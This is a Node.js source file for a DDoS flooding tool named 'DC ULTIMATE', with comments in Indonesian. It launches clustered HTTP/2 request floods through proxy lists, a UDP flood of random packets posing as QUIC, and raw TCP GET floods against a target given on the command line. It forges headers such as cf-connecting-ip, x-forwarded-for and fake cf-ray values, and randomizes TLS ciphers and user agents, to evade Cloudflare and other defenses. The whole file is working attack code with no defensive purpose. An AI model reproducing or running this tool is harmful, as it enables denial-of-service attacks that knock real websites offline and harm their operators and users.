const net = require("net");
const http2 = require("http2");
const tls = require("tls");
const cluster = require("cluster");
const url = require("url");
const crypto = require("crypto");
const fs = require("fs");
const dgram = require("dgram"); // Untuk HTTP/3 QUIC simulation
const os = require("os");

// ==================== KONFIGURASI ULTIMATE ====================
const CONFIG = {
    USE_HTTP3: true,
    USE_HTTP2: true,
    USE_RAW_SOCKET: true,
    BYPASS_INTENSITY: 5, // 1-10, makin tinggi makin agresif
    KEEPALIVE: true,
    PIPELINING: 10,
    MAX_STREAMS: 1000,
    WINDOW_SIZE: 65535 * 1000,
    TIMEOUT: 30000
};

// ==================== GLOBAL VARIABLES ====================
process.setMaxListeners(0);
require("events").EventEmitter.defaultMaxListeners = 0;

// ==================== LOAD FILES ====================
if (process.argv.length < 6) {
    console.log(`Usage: node DC.js target time rate thread proxy.txt`);
    process.exit();
}

const proxyFile = process.argv[6] || "proxy.txt";
const proxies = fs.existsSync(proxyFile) ? fs.readFileSync(proxyFile, "utf-8").toString().split(/\r?\n/).filter(p => p.trim()) : [];
const userAgents = fs.existsSync("ua.txt") ? fs.readFileSync("ua.txt", "utf-8").toString().split(/\r?\n/).filter(u => u.trim()) : [];

const args = {
    target: process.argv[2],
    time: ~~process.argv[3],
    rate: ~~process.argv[4],
    threads: ~~process.argv[5]
};

const parsedTarget = url.parse(args.target);
const targetHost = parsedTarget.hostname;
const targetPort = 443;

// ==================== ENHANCED HEADERS ====================
const lang_header = [     
    "he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7",
    "fr-CH,fr;q=0.9,en;q=0.8,de;q=0.7,*;q=0.5",
    "en-US,en;q=0.5",
    "en-US,en;q=0.9",
    "de-CH;q=0.7",
    "da,en-gb;q=0.8,en;q=0.7",
    "cs;q=0.5",
    'en-US,en;q=0.9',
    'en-GB,en;q=0.9',
    'en-CA,en;q=0.9',
    'en-AU,en;q=0.9',
    'en-NZ,en;q=0.9',
    'en-ZA,en;q=0.9',
    'en-IE,en;q=0.9',
    'en-IN,en;q=0.9',
    'ar-SA,ar;q=0.9',
    'id-ID,id;q=0.9',
    'ms-MY,ms;q=0.9',
    'th-TH,th;q=0.9',
    'vi-VN,vi;q=0.9',
    'zh-CN,zh;q=0.9',
    'zh-TW,zh;q=0.9',
    'ja-JP,ja;q=0.9',
    'ko-KR,ko;q=0.9',
];

const encoding_header = [
    'gzip, deflate, br',
    'compress, gzip',
    'deflate, gzip',
    'gzip, identity',
    '*'
];

const refers = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://search.yahoo.com/",
    "https://duckduckgo.com/",
    "https://www.baidu.com/",
    "https://yandex.ru/",
    "https://www.facebook.com/",
    "https://twitter.com/",
    "https://www.instagram.com/",
    "https://www.linkedin.com/",
    "https://www.reddit.com/",
    "https://www.tiktok.com/",
    "https://www.netflix.com/",
    "https://www.amazon.com/",
    "https://www.microsoft.com/",
    "https://github.com/",
    "https://stackoverflow.com/",
];

// ==================== BYPASS HEADERS ====================
const bypassHeaders = [
    { name: "cf-connecting-ip", value: () => `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}` },
    { name: "x-forwarded-for", value: () => `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}` },
    { name: "x-real-ip", value: () => `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}` },
    { name: "x-originating-ip", value: () => `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}` },
    { name: "x-remote-ip", value: () => `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}` },
    { name: "x-remote-addr", value: () => `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}` },
    { name: "x-client-ip", value: () => `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}` },
    { name: "cf-ray", value: () => `${crypto.randomBytes(8).toString('hex')}-${['DFW','LAX','JFK','LHR','NRT'][Math.floor(Math.random()*5)]}` },
    { name: "cf-visitor", value: () => '{"scheme":"https"}' },
    { name: "cdn-loop", value: () => 'cloudflare' },
    { name: "true-client-ip", value: () => `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}` },
    { name: "x-forwarded-proto", value: () => 'https' },
    { name: "x-forwarded-port", value: () => '443' },
    { name: "x-forwarded-host", value: () => parsedTarget.host },
    { name: "via", value: () => `1.1 ${crypto.randomBytes(4).toString('hex')}.proxy.com` },
    { name: "forwarded", value: () => `for=${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)};host=${parsedTarget.host};proto=https` },
];

// ==================== CIPHER SUITES ====================
const cplist = [
    "ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-GCM-SHA384:DHE-RSA-AES128-GCM-SHA256:kEDH+AESGCM:ECDHE-RSA-AES128-SHA256:ECDHE-ECDSA-AES128-SHA256:ECDHE-RSA-AES128-SHA:ECDHE-ECDSA-AES128-SHA:ECDHE-RSA-AES256-SHA384:ECDHE-ECDSA-AES256-SHA384:ECDHE-RSA-AES256-SHA:ECDHE-ECDSA-AES256-SHA:DHE-RSA-AES128-SHA256:DHE-RSA-AES128-SHA:DHE-RSA-AES256-SHA256:DHE-RSA-AES256-SHA:!aNULL:!eNULL:!EXPORT:!DSS:!DES:!RC4:!3DES:!MD5:!PSK",
    "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384",
    "TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-GCM-SHA384:DHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-SHA256:DHE-RSA-AES128-SHA256:ECDHE-RSA-AES256-SHA384:DHE-RSA-AES256-SHA384:ECDHE-RSA-AES256-SHA256:DHE-RSA-AES256-SHA256:HIGH:!aNULL:!eNULL:!EXPORT:!DES:!RC4:!MD5:!PSK:!SRP:!CAMELLIA",
    "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-CHACHA20-POLY1305:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384",
];

// ==================== ACCEPT HEADERS ====================
const accept_header = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8",
];

// ==================== TLS CONFIG ====================
const sigalgs = "ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384:rsa_pss_rsae_sha512:rsa_pkcs1_sha512";
const ecdhCurve = "X25519:secp256r1:secp384r1";
const secureOptions = crypto.constants.SSL_OP_NO_SSLv2 | crypto.constants.SSL_OP_NO_SSLv3 | crypto.constants.SSL_OP_NO_TLSv1 | crypto.constants.SSL_OP_NO_TLSv1_1 | crypto.constants.ALPN_ENABLED | crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION | crypto.constants.SSL_OP_CIPHER_SERVER_PREFERENCE;

const secureContext = tls.createSecureContext({
    ciphers: cplist[Math.floor(Math.random() * cplist.length)],
    sigalgs: sigalgs,
    honorCipherOrder: true,
    secureOptions: secureOptions,
    secureProtocol: "TLS_client_method"
});

// ==================== UTILITY FUNCTIONS ====================
function randomElement(elements) {
    return elements[Math.floor(Math.random() * elements.length)];
}

function randomInt(min, max) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

function randstr(length) {
    return crypto.randomBytes(length).toString('hex').substring(0, length);
}

function ip_spoof() {
    return `${randomInt(1,255)}.${randomInt(1,255)}.${randomInt(1,255)}.${randomInt(1,255)}`;
}

// ==================== HTTP/3 SIMULATION ====================
function startHttp3Flood(target, port, duration, rate) {
    const client = dgram.createSocket('udp4');
    let packetCount = 0;
    const endTime = Date.now() + (duration * 1000);
    
    const interval = setInterval(() => {
        if (Date.now() >= endTime) {
            clearInterval(interval);
            client.close();
            return;
        }
        
        for (let i = 0; i < rate / 10; i++) {
            try {
                // Simulasi QUIC packet
                const packet = Buffer.alloc(randomInt(800, 1400));
                packet.write('QUIC', 0);
                crypto.randomBytes(packet.length - 4).copy(packet, 4);
                
                client.send(packet, port, target, (err) => {
                    packetCount++;
                });
            } catch (e) {}
        }
    }, 100);
    
    return client;
}

// ==================== SOCKET CONNECTION MANAGER ====================
class NetSocket {
    constructor() {}

    HTTP(options, callback) {
        const parsedAddr = options.address.split(":");
        const addrHost = parsedAddr[0];
        const payload = "CONNECT " + options.address + ":443 HTTP/1.1\r\nHost: " + options.address + ":443\r\nConnection: Keep-Alive\r\n\r\n";
        const buffer = Buffer.from(payload);

        const connection = net.connect({
            host: options.host,
            port: ~~options.port,
            allowHalfOpen: true,
            writable: true,
            readable: true
        });

        connection.setTimeout(options.timeout * 1000);
        connection.setKeepAlive(true, 60000);
        connection.setNoDelay(true);

        connection.on("connect", () => {
            connection.write(buffer);
        });

        connection.on("data", chunk => {
            const response = chunk.toString("utf-8");
            const isAlive = response.includes("HTTP/1.1 200");
            if (!isAlive) {
                connection.destroy();
                return callback(undefined, "error: invalid response from proxy server");
            }
            return callback(connection, undefined);
        });

        connection.on("timeout", () => {
            connection.destroy();
            return callback(undefined, "error: timeout exceeded");
        });

        connection.on("error", error => {
            connection.destroy();
            return callback(undefined, "error: " + error);
        });
    }
}

// ==================== CLUSTER SETUP ====================
if (cluster.isMaster) {
    console.log(`============================================`);
    console.log(`🔥 DC ULTIMATE - BYPASS + H3 READY`);
    console.log(`============================================`);
    console.log(`Target: ${args.target}`);
    console.log(`Time: ${args.time}s`);
    console.log(`Rate: ${args.rate}`);
    console.log(`Threads: ${args.threads}`);
    console.log(`Proxy Count: ${proxies.length}`);
    console.log(`User Agents: ${userAgents.length}`);
    console.log(`HTTP/3: ${CONFIG.USE_HTTP3 ? '✅' : '❌'}`);
    console.log(`Bypass Intensity: ${CONFIG.BYPASS_INTENSITY}/10`);
    console.log(`============================================`);
    
    for (let counter = 1; counter <= args.threads; counter++) {
        cluster.fork();
    }
    
    setTimeout(() => {
        console.log(`\n✅ Attack completed: ${args.time}s elapsed`);
        process.exit();
    }, args.time * 1000);
    
} else {
    // ==================== WORKER PROCESS ====================
    const Socker = new NetSocket();
    const http3Clients = [];
    
    // Start HTTP/3 flood jika diaktifkan
    if (CONFIG.USE_HTTP3) {
        for (let i = 0; i < Math.ceil(args.threads / 10); i++) {
            const client = startHttp3Flood(targetHost, targetPort, args.time, args.rate);
            http3Clients.push(client);
        }
    }
    
    // ==================== MAIN FLOOD LOOP ====================
    function runFlooder() {
        if (proxies.length === 0) return;
        
        const proxyAddr = randomElement(proxies);
        const parsedProxy = proxyAddr.split(":");
        
        // Build headers dinamis
        const headers = {
            ":method": "GET",
            ":authority": targetHost,
            ":scheme": "https",
            ":path": parsedTarget.path || "/",
            "accept": randomElement(accept_header),
            "accept-language": randomElement(lang_header),
            "accept-encoding": randomElement(encoding_header),
            "user-agent": userAgents.length > 0 ? randomElement(userAgents) : "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "cache-control": "no-store, no-cache, must-revalidate, max-age=0",
            "pragma": "no-cache",
            "upgrade-insecure-requests": "1",
            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": randomElement(["none", "cross-site", "same-origin", "same-site"]),
            "sec-ch-ua": `"Google Chrome";v="${randomInt(100, 120)}", "Chromium";v="${randomInt(100, 120)}", "Not?A_Brand";v="99"`,
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": `"${randomElement(["Windows", "macOS", "Linux"])}"`,
            "referer": randomElement(refers),
            "x-forwarded-for": ip_spoof(),
            "x-forwarded-proto": "https",
        };
        
        // Tambahkan bypass headers secara acak
        for (let i = 0; i < CONFIG.BYPASS_INTENSITY; i++) {
            const bypass = randomElement(bypassHeaders);
            headers[bypass.name] = bypass.value();
        }
        
        const proxyOptions = {
            host: parsedProxy[0],
            port: ~~parsedProxy[1],
            address: targetHost + ":443",
            timeout: 10
        };

        Socker.HTTP(proxyOptions, (connection, error) => {
            if (error) return;

            connection.setKeepAlive(true, 900000);
            connection.setNoDelay(true);

            const tlsOptions = {
                port: 443,
                secure: true,
                ALPNProtocols: ["h2", "http/1.1"],
                ciphers: cplist[Math.floor(Math.random() * cplist.length)],
                sigalgs: sigalgs,
                socket: connection,
                ecdhCurve: ecdhCurve,
                host: targetHost,
                rejectUnauthorized: false,
                secureContext: secureContext,
                servername: targetHost,
                minVersion: 'TLSv1.2',
                maxVersion: 'TLSv1.3'
            };

            const tlsConn = tls.connect(443, targetHost, tlsOptions);
            tlsConn.setNoDelay(true);
            tlsConn.setKeepAlive(true, 60000);
            tlsConn.setMaxListeners(0);

            const client = http2.connect(parsedTarget.href, {
                protocol: "https:",
                settings: {
                    enablePush: false,
                    initialWindowSize: CONFIG.WINDOW_SIZE,
                    maxConcurrentStreams: CONFIG.MAX_STREAMS,
                    maxHeaderListSize: 65535
                },
                createConnection: () => tlsConn
            });

            client.setMaxListeners(0);

            client.on("connect", () => {
                let streamCount = 0;
                
                const attackInterval = setInterval(() => {
                    if (streamCount > args.rate * 10) {
                        // Reset stream count
                        streamCount = 0;
                    }
                    
                    for (let i = 0; i < args.rate; i++) {
                        const req = client.request(headers);
                        
                        req.on("response", () => {
                            req.close();
                        });
                        
                        req.end();
                        streamCount++;
                    }
                }, 100);
                
                // Simpan interval untuk cleanup
                client._interval = attackInterval;
            });

            client.on("close", () => {
                if (client._interval) clearInterval(client._interval);
                client.destroy();
                connection.destroy();
            });

            client.on("error", () => {
                if (client._interval) clearInterval(client._interval);
                client.destroy();
                connection.destroy();
            });
        });
    }

    // Jalankan multiple flooders per worker
    const flooderCount = Math.ceil(args.rate / 50) + 5;
    for (let i = 0; i < flooderCount; i++) {
        setInterval(runFlooder, randomInt(50, 200));
    }
    
    // Tambahan raw socket flood
    if (CONFIG.USE_RAW_SOCKET) {
        setInterval(() => {
            try {
                const socket = net.connect(targetPort, targetHost);
                socket.setTimeout(5000);
                socket.write(`GET ${parsedTarget.path || '/'} HTTP/1.1\r\nHost: ${targetHost}\r\n\r\n`);
                setTimeout(() => socket.destroy(), 1000);
            } catch (e) {}
        }, 100);
    }
}

// ==================== ERROR HANDLING ====================
process.on('uncaughtException', () => {});
process.on('unhandledRejection', () => {});

// ==================== GRACEFUL SHUTDOWN ====================
process.on('SIGINT', () => {
    console.log('\n⏹️  Stopping attack...');
    process.exit();
});